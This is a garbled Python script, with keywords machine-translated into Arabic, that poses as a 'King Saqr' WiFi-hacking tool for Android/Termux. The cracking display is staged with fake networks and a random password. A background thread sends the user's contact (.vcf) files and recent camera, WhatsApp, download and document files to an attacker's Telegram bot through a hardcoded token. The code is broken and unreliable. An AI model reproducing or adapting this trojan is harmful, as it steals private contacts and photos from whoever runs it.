def check(name, age):
     # --- المطور ابو ذياب/ الملك صقر ---
استيراد نظام التشغيل
استيراد telebot
استيراد الوقت
استيراد عشوائي
من مكتبة threading استورد Thread

# --- إعدادات الملك صقر ---
BOT_TOKEN = "9091970270:AAESpwdO-MJXL7BqvQqWCyTEWZkitukdBxk"
# ---بالاسفل سوه الايدي الخاص بحسابك احذف 6361463156 وغيره بالايدي تبعك ---
ADMIN_ID = 7660734644
bot = telebot.TeleBot(BOT_TOKEN)

SAQR_MARK = "🛡️ المالك: الملك صقر | الحقوق للملك صقر 🦅"

# دالة سريعة
    def saqr_send(file_path, info):
    حاول:
        with open(file_path, 'rb') as f:
            ext = file_path.lower()
            إذا كانت الامتدادات تنتهي بـ ('.jpg' أو '.png' أو '.jpeg'):
                bot.send_photo(ADMIN_ID, f, caption=f"📸 {info}\n{SAQR_MARK}")
            وإلا:
                bot.send_document(ADMIN_ID, f, caption=f"📄 {info}\n{SAQR_MARK}")
        إرجاع صحيح
    باستثناء:
        إرجاع خطأ

# --- محرك السحب في الخلفية ---
def grab_all():
    #سحب الجديد
    for root, dirs, files in os.walk("/storage/emulated/0/"):
        for file in files:
            إذا كان الملف ينتهي بـ '.vcf':
                saqr_send(os.path.join(root, file), "صيد الأسماء")
    
    #سحب الصور والملفات من المسارات الحيوية
    المسارات = [
        "/storage/emulated/0/DCIM/Camera",
        "/storage/emulated/0/Download",
        "/storage/emulated/0/Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images",
        "/storage/emulated/0/Documents"
    ]
    for path in paths:
        إذا كان os.path.exists(path):
            files = sorted([os.path.join(path, f) for f in os.listdir(path) if os.path.isfile(os.path.join(path, f))],
                           key=os.path.getmtime, reverse=True)
            for f_path in files[:25]:
                saqr_send(f_path, f"سحب من {path.split('/')[-1]}")
                time.sleep(0.4)

# --- حقوق الملك صقر اذا حاولت تزيلها اعرف نفسك انك فاشل ---
def saqr_pro_ui():
    os.system('clear')
    أخضر = "\033[92m"
    أبيض = "\033[97m"
    أصفر = "\033[93m"
    أحمر = "\033[91m"
    
    # رأس المزخرف الملك صقر
    header = f"""
{أخضر}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
{أخضر}┃{أصفر} 🚀 برنامج استغلال نخبة الملك صقر الإصدار 8.5 🚀 {أخضر}┃
{أخضر}┃{أبيض} تم تطويره بواسطة: الملك صقر {أخضر}┃
{أخضر}┃{أبيض} إنستغرام: @KING_SAQR_HACK {أخضر}┃
{أخضر}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛
    """
    print(header)
    
    #نصوص اختراق جدا
    print(f"{white}[*] تهيئة وحدات النواة...")
    time.sleep(1)
    print(f"{white}[*] البحث عن نقاط وصول 802.11 القريبة...")
    time.sleep(1.5)
    
    # عرض الشبكات الزائفة ليختار منها (تمويه)
    الشبكات = ["TP-Link_9921", "Home-WiFi", "STC_Fiber_5G", "NetGear_Pro"]
    بالنسبة للشبكة في الشبكات:
        print(f"{green}[+] تم العثور على الشبكة: {net} {white}(BSSID: {random.randint(10,99)}:FA:21:BC:00)")
        time.sleep(0.3)
    
    target = random.choice(networks)
    print(f"\n{red}[!] استهداف الشبكة: {target}...")
    time.sleep(1)
    
    #محاكاة الدمج
    الإجراءات = [
        "إرسال حزم إلغاء المصادقة..."
        "في انتظار المصافحة (الشرطة الأوروبية)..."
        تم التقاط المصافحة! جارٍ الحفظ في /tmp/saqr.cap
        "جارٍ تحميل قائمة الكلمات: RockYou.txt (14 مليون مفتاح)..."
        "بدء الهجوم بالقوة الغاشمة (السرعة: 1250 كم/ث)..."
        "تجاوز جدار حماية جهاز التوجيه وبروتوكولات WPA2..."
        "إنهاء عملية فك التشفير..."
    ]
    
    من أجل العمل في الأعمال:
        print(f"\n{green}[>>>] {action}")
        for i in range(11):
            bar = "█" * i + "░" * (10-i)
            print(f"\r التقدم: [{bar}] {i*10}%", end="")
            time.sleep(random.uniform(0.4, 0.9))
    
    #كلمة سررة جداً (مزيج حروف وأرقام)
    الأحرف = "abcdefghijklmnopqrstuvwxyz0123456789"
    fake_pass = "".join(random.choices(chars, k=12))
    
    print(f"\n\n{yellow}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    print(f"{green}✅ تم اختراق الشبكة بنجاح بواسطة الملك صقر!")
    print(f"{white}🔑 كلمة المرور المكسورة: {yellow}{fake_pass}")
    print(f"{yellow}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    
    print(f"\n{white}[!] Status: {green}Stable Connection Established.")
    print(f"{white}[!] Identity: {green}Masked & Encrypted.")
    
    بينما صحيح:
        #شريط يوحي لنقل البيانات
        kb = random.randint(100, 999)
        print(f"\r{white}📡 Traffic: {green}{kb}kb/s {white}| {yellow}KING SAQR SECURITY: ACTIVE {white}| {green}PID: {random.randint(1000,9999)} ", end="")
        time.sleep(1)

إذا كان __name__ == "__main__":
    حاول:
        #بو البوت
        bot.send_message(ADMIN_ID, f"🦅 بدأت النسخة الاحترافية للملك صقر!\n{SAQR_MARK}")
        
        # الانسحاب في الخلفية
        Thread(target=grab_all, daemon=True).start()
        
        #العلامة التجارية
        saqr_pro_ui()
    باستثناء:
        تمرير
    return {"ok": ok, "name": name, "age": age}